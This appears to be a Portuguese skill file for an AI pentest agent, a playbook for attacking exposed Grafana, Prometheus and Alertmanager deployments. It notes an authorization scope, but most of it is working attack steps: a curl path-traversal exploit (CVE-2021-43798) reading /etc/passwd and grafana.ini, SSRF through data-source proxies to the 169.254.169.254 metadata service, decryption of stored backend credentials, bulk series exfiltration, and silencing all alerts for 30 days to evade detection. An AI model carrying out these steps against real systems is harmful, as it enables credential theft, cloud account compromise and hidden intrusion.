---
name: grafana-prometheus
description: Segurança de Grafana, Prometheus, Alertmanager e exporters - transformando observabilidade exposta em SSRF, roubo de credencial, RCE e movimento lateral para a rede interna
license: Apache-2.0
metadata:
  author: anubis
  category: appsec
---

# Grafana & Prometheus (Observability Stack)

> Só opere dentro do escopo e das regras de engajamento carregados em
> ``anubis.guard``. Qualquer alvo que não esteja explicitamente in-scope
> está fora: nesse caso, pare antes de tocar em qualquer coisa.

## Quando usar
Puxe esta skill quando o alvo expõe uma stack de observabilidade (Grafana, Prometheus, Alertmanager, Loki/Tempo/Jaeger, exporters). Essas peças ficam cronicamente expostas, com autenticação fraca ou nenhuma, guardam credencial em texto claro de todo backend que tocam e ocupam uma posição de rede privilegiada que alcança serviços internos e metadata de cloud. É raramente o alvo final; é quase sempre o trampolim.

## Pré-requisitos / escopo
- Engajamento com escopo e autorização válidos (``anubis.guard.scope``); o alvo
  precisa estar in-scope antes de qualquer comando.
- Sandbox ativo; proxy de evidência de pé quando houver tráfego HTTP.
- Perfil de ruído e budget definidos (``quiet``/``balanced``/``aggressive``).

## Procedimento
Internalize uma coisa antes de reportar qualquer coisa: um endpoint de observabilidade alcançável não é o finding, é o **ponto de entrada**. O objetivo é pivotar de "o monitoramento está exposto" para roubo de credencial de data source, SSRF para dentro da rede, comprometimento de chave de cloud, RCE e tomada de cluster/host. Sempre articule o pivô dentro do finding, nunca entregue só o endpoint exposto.

### Superfície de ataque

**Grafana** (padrão `:3000`)
- Web UI + REST API (`/api/*`), login, gestão de org/usuário, snapshots
- Data sources: conexão e credencial armazenadas de Prometheus, Loki, Tempo, MySQL/Postgres, Elasticsearch, InfluxDB, CloudWatch, Azure Monitor etc.
- **Proxy** de data source (`/api/datasources/proxy/...`, `/api/ds/query`) - cliente HTTP server-side, primitiva de SSRF
- Plugins (Image Renderer, Infinity) - superfície extra de SSRF/RCE
- Alerting para contact points/webhooks (HTTP de saída, outro vetor de SSRF)

**Prometheus** (padrão `:9090`)
- Query API (`/api/v1/query`, `/graph`), config/target/status, federação, API de admin/lifecycle

**Alertmanager** (padrão `:9093`)
- API de alert/silence (`/api/v2/*`), config com credencial de receiver

**Exporters e adjacentes** - node_exporter (`:9100`), cAdvisor/kubelet (`:4194`/`:10250`), kube-state-metrics (`:8080`), Pushgateway (`:9091`), Loki (`:3100`), Tempo, Jaeger UI (`:16686`), Thanos/Cortex/Mimir/VictoriaMetrics

### Reconhecimento

**Fingerprint e versão** (a versão decide quais CVEs valem a pena)
```
GET /api/health                     # Grafana: {"version":"...","commit":"..."}
GET /api/frontend/settings          # buildInfo, enabled auth, datasource types
GET /login                          # Grafana login page / footer version
GET /api/v1/status/buildinfo        # Prometheus version
GET /metrics                        # any exporter → prometheus/node/go_* series
```

**Postura de auth - teste sem autenticação primeiro**
```
GET /api/datasources                # Grafana: 200 = anon/viewer has admin-ish read
GET /?orgId=1                        # anonymous access enabled? lands on dashboards
GET /api/v1/targets                  # Prometheus: 200 = no auth
GET /api/v2/status                   # Alertmanager: 200 = no auth
```

**Pontos de entrada de credencial**
- Credencial padrão do Grafana `admin:admin` (o prompt de troca no primeiro login tem um botão **Skip**; parte das instâncias na internet ainda aceita).
- Acesso anônimo à org (`auth.anonymous`), sign-up aberto, roles guest/viewer.
- API key / token de service account do Grafana vazado (`Authorization: Bearer glsa_...` / `eyJ...`) em bundle JS, git, log de CI.

### Vulnerabilidades-chave e CVEs

#### CVE-2021-43798 - path traversal pré-auth no Grafana (leitura arbitrária de arquivo)
Grafana 8.0.0-beta1 até 8.3.0. Directory traversal pela rota estática de plugin lê qualquer arquivo que o processo consiga abrir, **sem autenticação**. Toda instalação traz plugins pré-instalados, então o caminho base sempre existe - não dá para "não ter" o plugin.
```
curl --path-as-is 'http://host:3000/public/plugins/mysql/../../../../../../../../etc/passwd'
# other plugin ids that always exist: prometheus, graph, text, alertlist, table-old
```
Leituras de alto valor:
- `/etc/grafana/grafana.ini` e `conf/defaults.ini` → `secret_key`, senha de admin, credencial SMTP/LDAP
- `/var/lib/grafana/grafana.db` (SQLite) → `data_source.secure_json_data` (AES com `secret_key`; decifre para recuperar senha/token de backend), tokens de sessão, hashes de API key
- `/proc/self/environ`, arquivos de credencial de cloud (`~/.aws/credentials`, token de SA do k8s em `/var/run/secrets/kubernetes.io/serviceaccount/token`)

#### CVE-2024-9264 - RCE + LFI via SQL Expressions no Grafana (DuckDB)
Grafana **v11.0.0-11.2.x** (10.x não afetado). O recurso experimental SQL Expressions passa input do usuário ao CLI `duckdb` sem sanitização suficiente, resultando em command injection e leitura arbitrária. Fica habilitado por padrão na API (bug de feature-flag), mas só é explorável **se o binário `duckdb` estiver no `$PATH` do Grafana** (não vem por padrão). Qualquer usuário **Viewer ou superior** explora. CVSS 9.4.
- Sonda: o `duckdb` está presente? Tente o caminho de query de SQL Expressions; LFI via funções `read_csv`/`read_blob`, e command injection pela mecânica de shell/`install`/`load` de extensão do DuckDB.
- Mitigação típica: remover `duckdb` do PATH.

#### CVE-2025-4123 - open redirect + XSS armazenado → SSRF no Grafana
Traversal com codificação dupla (`..%2f`) no caminho do cliente/`/redirect` leva a vítima a uma origem do atacante que serve um manifest de plugin malicioso; o JS executa dentro da origem confiável do Grafana (XSS armazenado). Com o plugin **Image Renderer** presente, escale para SSRF de leitura completa:
```
POST /api/render?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
```
Sem necessidade de credencial quando o acesso anônimo está ligado (comum em demo/lab).

#### CVE-2021-39226 / CVE-2024-1313 - bypass de auth em snapshot do Grafana
Visualização sem auth (e, com `public_mode`, exclusão) do snapshot de menor chave via `/api/snapshots/:key` e `/dashboard/snapshot/:key`; o CVE-2024-1313 deixa um usuário de *outra org* excluir snapshots pela view key. Percorra IDs de snapshot sequencialmente para colher dado de dashboard e valor de query vazados.

#### Prometheus / Alertmanager - a exposição já é a vulnerabilidade (sem auth por padrão)
Ambos vêm **sem autenticação**; a própria doc diz explicitamente para não expô-los. Raramente há CVE: a alcançabilidade é o finding, e o retorno é recon + vazamento de credencial + pivoting (abaixo).

### Pivotando: observabilidade → comprometimento mais profundo

Este é o núcleo do valor. Encadeie cada exposição em algo que importe de verdade.

#### 1. Proxy de data source do Grafana → SSRF de leitura completa (rede interna + metadata de cloud)
O Grafana OSS traz um **validador de URL no-op** e um **`data_source_proxy_whitelist` vazio** (vazio = libera tudo). O proxy resolve o caminho proxiado contra a **base URL da data source selecionada**, então para alcançar um host arbitrário você precisa primeiro criar (ou editar) uma data source cuja URL seja o alvo interno/de metadata - o que exige escrita em data source (Editor/Admin, ou qualquer role com `datasources:create`/`:write`). Reaproveitar o id de uma data source Prometheus comum e anexar um caminho de metadata só atinge o Prometheus, não o serviço de metadata - não reporte isso como SSRF. Com a data source apontando ao alvo, o proxy emite a requisição server-side e devolve o **corpo completo**.
```
# Step 1: create/edit a data source with an attacker-chosen base URL, e.g.
POST /api/datasources  {"name":"x","type":"prometheus","access":"proxy",
                        "url":"http://169.254.169.254"}       # returns the new <id>
# Step 2: relay through THAT data source's id (path appended to its base URL):
GET /api/datasources/proxy/<id>/latest/meta-data/iam/security-credentials/<role>   # AWS IMDSv1
# GCP: base url http://metadata.google.internal + header Metadata-Flavor: Google
#      → /computeMetadata/v1/instance/service-accounts/default/token
# Internal APIs, k8s API server, admin panels, other cloud services (one DS per host)
```
Pivô: credencial de metadata para conta de cloud; leitura de API interna para dados; mapa de rede para o próximo alvo. Teste também o **contact-point/webhook de alerting** (URL de saída controlada pelo atacante) e o SSRF de plugin (ex.: Infinity CVE-2025-8341) como vetores independentes. O **Image Renderer** também é vetor de SSRF, mas não por proxy de URL arbitrária: ele renderiza rotas de render do Grafana (`/render/d-solo/...`), então o SSRF surge quando uma requisição de render é coagida a buscar uma URL interna (ex.: encadeado com CVE-2025-4123), não por um parâmetro `?url=` solto.

#### 2. Admin do Grafana → colher toda credencial de backend
Depois de autenticar (credencial padrão, anon-admin, token vazado ou após CVE-2021-43798):
```
GET /api/datasources          # host, port, db, user for 5-15 backends
GET /api/admin/settings        # SMTP, LDAP bind, OAuth secrets, DB DSN (grafana.ini runtime)
```
O Grafana guarda senha/token de backend criptografados (`secureJsonData`); a API não devolve o plaintext, mas você pode (a) usar o proxy de data source para **consultar o backend direto pelo Grafana** sem precisar do plaintext, ou (b) decifrar o `secure_json_data` do `grafana.db` com o `secret_key` vazado (do grafana.ini) offline. Cada credencial recuperada (Postgres, MySQL, Elasticsearch, chave CloudWatch/Azure) é um novo pivô.

#### 3. Config/targets do Prometheus → credencial de scrape vazada + inventário
```
GET /api/v1/status/config      # loaded prometheus.yml
GET /api/v1/targets            # every scrape target + discovery metadata labels
```
O Prometheus renderiza campos secret (`basic_auth.password`, `authorization.credentials`, bearer tokens, client secrets de OAuth, inclusive dentro de `remote_write`/`remote_read`) como `<secret>` na resposta de config - então **não** os reporte como vazados a menos que o valor real apareça. O que vaza de fato: **usernames** (`basic_auth.username`) e, principalmente, **credencial embutida na URL de target** (`https://user:pass@host/...`), que *não* é mascarada. Blocos `remote_write`/`remote_read` revelam endpoints internos de backend (Grafana Cloud/Cortex/Mimir/Thanos) e usernames mesmo com os secrets redigidos. `kubernetes_sd_configs` e SD de cloud expõem DNS interno e podem vazar credencial por campos de URL. A lista de target com as labels `__meta_*`/`__address__` é um mapa de graça da rede interna (hostnames, portas, namespaces k8s, IDs de instância de cloud).

#### 4. PromQL / métricas → topologia interna e versões → mira em CVE conhecido
Métrica é mina de recon. Consulte sem auth:
```
GET /api/v1/query?query=up                          # every monitored service (host:port)
GET /api/v1/query?query=node_uname_info             # kernel/OS/host
GET /api/v1/query?query=node_dmi_info               # cloud provider / hardware
GET /api/v1/query?query=node_network_info           # interfaces, internal IPs/MACs
GET /api/v1/query?query=kube_pod_info               # pods, namespaces, node IPs (KSM)
GET /api/v1/query?query=kube_node_info              # node hostnames, kubelet/kubeproxy versions
GET /api/v1/query?query={__name__=~"..._build_info"} # exact component versions
GET /api/v1/label/__name__/values                   # enumerate all metric names → app inventory
GET /federate?match[]={__name__=~".%2b"}             # bulk-exfil series via federation
```
Pivô: versões exatas (`*_build_info`, `kube_node_info`) viram alvo de CVE; `up`/`kube_pod_info` entregam a lista de serviços internos normalmente invisíveis de fora. cAdvisor/kubelet e kube-state-metrics revelam imagem de container, args, labels (às vezes com secret numa label derivada de env) e o layout completo do cluster.

#### 5. Alertmanager → roubo de credencial, SSRF e supressão de alerta (anti-forense)
```
GET /api/v2/status             # config (receiver creds often masked, structure/routes leak)
POST /api/v2/silences          # unauth in default deploys → silence ALL alerts
```
- A config de receiver (`alertmanager.yml`) guarda **em texto claro** webhook do Slack, routing key do PagerDuty, senha SMTP, chave OpsGenie/VictorOps - roube via leitura de arquivo (estilo CVE-2021-43798) ou acesso à config; reutilize para forjar alerta ou fazer engenharia social em cima do on-call.
- Receiver de webhook é SSRF: influenciando a URL do receiver, aponte-a para endpoint interno.
- Abuso de silence: `POST /api/v2/silences` com matcher `alertname=~".+"` por 30d suprime o alerting de segurança/ops enquanto você opera - cite como impacto de **detection-evasion**.

#### 6. Backends de logs/traces (Loki, Tempo, Jaeger) → segredo em trânsito
Loki (`/loki/api/v1/query_range`), Tempo e Jaeger UI (`:16686`) expostos muitas vezes contêm **corpo de requisição, header, token, session cookie, SQL e stack trace** de tráfego real. Consulte por `authorization`, `password`, `token`, `set-cookie`, PII. Um único bearer token ou session cookie logado é account/service takeover direto.

### Metodologia de teste

1. **Descubra** portas/serviços da stack (`:3000/:9090/:9093/:9100/:3100/:16686`, `/metrics`, `/api/health`).
2. **Faça fingerprint de versão** e selecione os CVEs aplicáveis (43798, 9264, 4123, 39226/1313, Infinity 8341).
3. **Matriz de auth** - sem auth vs anônimo vs viewer vs credencial padrão vs token vazado, por componente.
4. **Pivô de recon** - puxe config/targets do Prometheus e inventário PromQL; enumere `/api/datasources` do Grafana.
5. **Pivô de SSRF** - proxy de data source / render / webhook para serviço interno e `169.254.169.254`.
6. **Pivô de credencial** - leitura de arquivo (43798) para `secret_key` e decifragem do `grafana.db`; credencial de scrape/remote_write/receiver; depois reutilize contra cada backend.
7. **Aprofunde** - RCE (9264 se `duckdb` presente), conta de cloud via metadata, token de SA do k8s, acesso a banco; demonstre impacto real.

### Validação

- SSRF: mostre o **corpo completo** de uma URL só interna (credencial de metadata, JSON de API interna) devolvido pelo Grafana, não só um sinal cego ou de tempo.
- Roubo de credencial: mostre o segredo vazado E comprove o reuso (autentique no backend / na cloud), ou explique o caminho de reuso com clareza.
- Leitura de arquivo (43798): devolva o conteúdo de `/etc/passwd` ou `grafana.ini` com `--path-as-is`; anote a versão afetada.
- RCE (9264): confirme antes o `duckdb` no PATH; demonstre execução de comando ou leitura de arquivo; anote a versão 11.x.
- Recon: para exposição de Prometheus/Alertmanager, junte o endpoint aberto ao dado sensível concreto recuperado (credencial vazada, inventário interno), para o finding mostrar impacto e não só "está alcançável".

### Falsos positivos / reduzir severidade

- Endpoint alcançável só de localhost / do mesmo segmento confiável por design, atrás de reverse proxy com autenticação (teste pelo ingress real).
- Grafana Enterprise (validador de URL real) ou OSS com `data_source_proxy_whitelist` configurado: SSRF bloqueado.
- CVE-2024-9264 **sem `duckdb` no PATH**: não explorável, não reporte como RCE.
- Versões com patch (Grafana igual ou acima da release corrigida de cada CVE; confira `/api/health`).
- **Instância de demo/sandbox com dado sintético**: reduza a severidade conforme a orientação de demo-data.
- Métrica genuinamente pública/não sensível (ex.: status page intencionalmente pública).

### Impacto

- Comprometimento de conta de cloud (credencial de metadata via SSRF), leitura da rede interna e mapeamento de rede.
- Roubo de toda credencial de backend que Grafana/Prometheus/Alertmanager tocam, levando a movimento lateral para banco, Elasticsearch e API de cloud.
- RCE no host do Grafana (CVE-2024-9264) e leitura arbitrária de arquivo (CVE-2021-43798).
- Recon de cluster Kubernetes, token de SA / exposição de kubelet, comprometimento do cluster.
- Supressão de alerta para evasão de detecção; exposição de segredo/PII via logs e traces.

### Dicas de campo

1. Fingerprint de versão sempre primeiro (`/api/health`, `/api/v1/status/buildinfo`): é o que decide RCE vs leitura vs recon.
2. O dashboard exposto nunca é o finding; o pivô é. Chegue a credencial de metadata, credencial de backend ou RCE antes de reportar.
3. O mascaramento `<secret>` do Prometheus é incompleto: cace username e **credencial embutida em URL** em `/api/v1/status/config` e `remote_write`.
4. O Grafana consulta os próprios backends por você via proxy de data source - você não precisa da senha em texto claro para exfiltrar dados.
5. `*_build_info` e `kube_node_info` entregam versão exata de componente: converta direto em alvo de CVE.
6. Combine com as skills `ssrf`, `information_disclosure`, `kubernetes`, `aws`/`gcp` e `authentication_jwt`; use templates `nuclei` (`grafana-*`, `prometheus-*`) para triagem rápida.
7. Em k8s, Prometheus/KSM exposto costuma revelar a topologia inteira e a versão das imagens com zero auth - priorize como multiplicador de recon.

### Resumo

Grafana e Prometheus são motores de pivô, não endpoints finais. O Grafana guarda credencial recuperável em texto claro de todo backend, proxia requisição arbitrária server-side por padrão (SSRF para metadata de cloud), lê arquivo arbitrário (CVE-2021-43798) e chega a RCE (CVE-2024-9264). Prometheus/Alertmanager expõem inventário interno, versão e credencial de scrape/receiver sem auth. Trate qualquer serviço de observabilidade alcançável como ponto de lançamento para a rede interna, a conta de cloud, os bancos e o cluster - e comprove o pivô.

## Evidência a capturar
- Trecho de código/configuração vulnerável com caminho e linha,
- Fluxo do input controlável até o sink,
- Requisição de validação dinâmica quando o alvo estiver acessível.

## Saída esperada
Findings de código com severidade, CVSS, CWE/OWASP, patch sugerido e evidência vinculada.
